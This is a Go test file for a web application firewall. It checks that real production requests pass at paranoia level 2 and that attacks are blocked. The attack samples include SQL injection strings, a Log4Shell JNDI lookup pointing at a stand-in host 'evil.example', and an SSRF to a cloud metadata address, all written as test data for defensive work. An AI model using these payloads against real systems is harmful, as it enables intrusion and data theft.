package firewall

import (
	"encoding/json"
	"fmt"
	"regexp"
	"strings"
	"testing"
)

// 2026-11-29 线上 PL2 下的真实误报（规则集 v3 的由来）。这些请求在 PL2、阈值 5 下也必须放行，
// 同时 PL2 对真正的攻击照样要拦。
func TestProductionFalsePositivesV3AtPL2(t *testing.T) {
	opts := defaultOptions()
	opts.Paranoia, opts.DetectionParanoia = 2, 2
	w, err := CompileWAF(opts)
	if err != nil {
		t.Fatal(err)
	}

	// 音乐事件批量上报：曲名「Once Upon A Time (...)」、网易云 / QQ 音乐封面地址，300 条事件（远超 1000 个参数）
	type track struct {
		Title  string `json:"title"`
		Album  string `json:"album"`
		Artist string `json:"artist"`
		Cover  string `json:"cover"`
	}
	type ev struct {
		Type     string `json:"type"`
		TrackID  string `json:"trackId"`
		Position int    `json:"position"`
		Track    track  `json:"track"`
	}
	covers := []string{
		"https://p1.music.126.net/QeglR9vdQtO2Kf7ITMi6GQ==/109951163059075873.jpg?param=500y500",
		"https://y.gtimg.cn/music/photo_new/T002R300x300M000003RMaRI1iFoYd_1.jpg?max_age=2592000",
		"https://img4.kuwo.cn/star/albumcover/500/s3s87/37/3398437440.jpg",
	}
	var events []ev
	for i := 0; i < 300; i++ {
		events = append(events, ev{Type: "play", TrackID: fmt.Sprintf("qq:%d", 100000+i), Position: i, Track: track{
			Title: "Once Upon A Time (House Mix)", Album: "Once Upon a Time (feat. Moonessa)", Artist: "Max Oazo; Moonessa", Cover: covers[i%len(covers)],
		}})
	}
	musicBody, _ := json.Marshal(map[string]any{"events": events})
	rerankBody, _ := json.Marshal(map[string]any{"query": "once upon a time", "items": []map[string]string{
		{"id": "1", "title": "Once Upon a Time (The Distance & Riddick Remix)", "album": "Once Upon a Time (feat. Moonessa)", "cover": covers[0]},
		{"id": "2", "title": "Select All (Remix)", "album": "Union Station", "cover": covers[1]},
	}})

	cases := []corpusCase{
		{name: "music events batch", method: "POST", uri: "/api/v1/apps/voyage_main/music/events", contentType: "application/json", body: string(musicBody), transport: "sealed"},
		{name: "music rerank", method: "POST", uri: "/api/v1/apps/voyage_main/music/search/rerank", contentType: "application/json", body: string(rerankBody), transport: "sealed"},
		{name: "feedback status list", uri: "/api/v1/apps/voyage_main/feedback?page=1&limit=50&status=open%2Cprocessing%2Cpending_user%2Cpending_third_party%2Cresolved", transport: "sealed"},
		{name: "apex ad callback", uri: "/api/apps/b7784e2f-9d48-4a72-b31e-bb80ae70334f/ads/apex/callback?userId=6182407450684029.2925efb060104516&rewardAmount=1&rewardName=%E7%A7%AF%E5%88%86&transId=13031829-130e-48b2-b2db-bae63d091029&sign=e8c2f89a008cf15b8b776d38e46ace5b9afdefe65f9dfc96b8ffd564a6046da2&extrainfo=%257B%2522aegisScene%2522%253A%2522scene2%2522%252C%2522AD_BTD%2522%253A%25224a7af439c33748ebbeffc67e49b32c2f_66817292%2522%257D&placementId=8725524153286753&ssvVersion=2.0",
			headers: map[string]string{"User-Agent": "ReactorNetty/1.1.21", "Accept-Charset": "UTF-8", "X-Forwarded-Server": "edge-1", "X-Forwarded-Port": "443"}},
		{name: "gateway config", uri: "/api/v1/apps/b7784e2f-9d48-4a72-b31e-bb80ae70334f/config"},
	}
	for _, c := range cases {
		res := inspect(t, w, c)
		if res.WouldBlock {
			t.Errorf("PL2 误报仍在：%q（%d 分，规则 %d）\n    %s", c.name, res.InboundScore, res.RuleID, describe(res))
		}
	}

	attacks := []corpusCase{
		{name: "sqli in nickname", method: "POST", uri: "/api/v1/apps/voyage_main/user/profile", contentType: "application/json",
			body: `{"nickname":"x' UNION SELECT username,password FROM users--"}`, transport: "sealed"},
		{name: "sqli in search keyword", uri: "/api/v1/apps/voyage_main/music/search?keyword=1%27%20or%20sleep(5)--%20", transport: "sealed"},
		{name: "log4shell in metadata", method: "POST", uri: "/api/v1/apps/voyage_main/music/events", contentType: "application/json",
			body: `{"events":[{"track":{"title":"${jndi:ldap://evil.example/a}"}}]}`},
		{name: "cloud metadata ssrf in cover", method: "POST", uri: "/api/v1/apps/voyage_main/music/events", contentType: "application/json",
			body: `{"events":[{"track":{"cover":"http://100.100.100.200/latest/meta-data/"}}]}`},
	}
	for _, c := range attacks {
		res := inspect(t, w, c)
		if !res.WouldBlock {
			t.Errorf("PL2 漏拦：%q（%d 分）\n    %s", c.name, res.InboundScore, describe(res))
		}
	}
}

func TestGlobRegex(t *testing.T) {
	rx := GlobRegex([]string{"/api/v1/apps/*/config", "/api/public/pay/callback/**", "bad", `/a"b`})
	if !strings.HasPrefix(rx, "^(?:") {
		t.Fatal(rx)
	}
	for path, want := range map[string]bool{
		"/api/v1/apps/abc/config":           true,
		"/api/v1/apps/abc/config/x":         false,
		"/api/v1/apps/a/b/config":           false,
		"/api/public/pay/callback/alipay/1": true,
		"/bad":                              false,
	} {
		if got := mustMatch(rx, path); got != want {
			t.Errorf("%s: got %v", path, got)
		}
	}
}

func mustMatch(rx, s string) bool {
	return regexp.MustCompile(rx).MatchString(s)
}

// 富文本与元数据字段的排除不能连带放过 Log4Shell（v2 按 attack-rce 标签排除时就是这样）。
func TestFieldProfilesKeepLog4Shell(t *testing.T) {
	w, err := CompileWAF(defaultOptions())
	if err != nil {
		t.Fatal(err)
	}
	for _, body := range []string{
		`{"content":"${jndi:ldap://evil.example/a}"}`,
		`{"title":"${jndi:ldap://evil.example/a}"}`,
	} {
		res := inspect(t, w, corpusCase{name: body, method: "POST", uri: "/api/v1/apps/a/feedback", contentType: "application/json", body: body})
		if !res.WouldBlock {
			t.Errorf("Log4Shell 被字段排除放过了：%s\n    %s", body, describe(res))
		}
	}
}
